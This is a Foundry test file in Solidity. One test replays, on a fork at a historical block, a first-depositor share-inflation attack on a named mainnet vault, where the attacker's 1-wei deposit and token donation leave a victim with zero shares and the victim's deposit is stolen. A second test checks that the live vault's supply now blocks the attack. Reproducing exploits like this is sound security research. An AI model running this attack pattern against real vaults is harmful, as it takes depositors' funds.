// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "forge-std/console2.sol";

interface IERC20F {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IVaultF {
    function deposit(uint256, uint256, address) external returns (uint256);
    function withdraw(uint256, address) external returns (uint256, uint256);
    function totalSupply() external view returns (uint256);
    function token0() external view returns (address);
    function token1() external view returns (address);
    function allowToken0() external view returns (bool);
    function allowToken1() external view returns (bool);
}

/// @notice Historical fork reproduction (block 20630545) and live-state guard check (block 26682321).
contract Ex12ForkTest is Test {
    address constant VAULT = 0x2e39d3dAbF280E51a5FB20983Ae68884E5ebAE2a;
    address constant AUSD = 0x00000000eFE302BEAA2b3e6e1b18d08D69a9012a;
    address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
    address constant AUSDPOOL = 0xe56f322182834d4b9Bc7E39d4e0f2863c19D07C6;
    address constant ATTACKER = address(0xA11CE);
    address constant VICTIM = address(0xB0B);

    function test_historical_firstDepositorInflation() public {
        vm.createSelectFork(vm.envString("FORK_URL"), 20_630_545);
        IVaultF v = IVaultF(VAULT);
        require(v.totalSupply() == 0, "historical supply not zero");
        vm.prank(AUSDPOOL); IERC20F(AUSD).transfer(ATTACKER, 30e6);
        vm.prank(AUSDPOOL); IERC20F(AUSD).transfer(VICTIM, 5e6);
        uint256 before0 = IERC20F(AUSD).balanceOf(ATTACKER);
        vm.startPrank(ATTACKER);
        IERC20F(AUSD).approve(VAULT, type(uint256).max);
        uint256 shares = v.deposit(1, 0, ATTACKER);
        IERC20F(AUSD).transfer(VAULT, 20e6);
        vm.stopPrank();
        vm.startPrank(VICTIM);
        IERC20F(AUSD).approve(VAULT, type(uint256).max);
        uint256 victimShares = v.deposit(5e6, 0, VICTIM);
        vm.stopPrank();
        vm.prank(ATTACKER);
        v.withdraw(shares, ATTACKER);
        uint256 profit = IERC20F(AUSD).balanceOf(ATTACKER) - before0;
        console2.log("EX12 historical victim shares", victimShares);
        console2.log("EX12 historical attacker profit raw AUSD", profit);
        assertEq(victimShares, 0, "victim must mint 0 shares at historical block");
        assertEq(profit, 5e6, "attacker steals victim deposit");
    }

    function test_live_vault_not_empty_guard() public {
        vm.createSelectFork(vm.envString("FORK_URL"), 26_682_321);
        IVaultF v = IVaultF(VAULT);
        uint256 ts = v.totalSupply();
        console2.log("EX12 live totalSupply", ts);
        assertGt(ts, 1, "live vault is not zero/dust supply; seed guard must abort");
    }
}
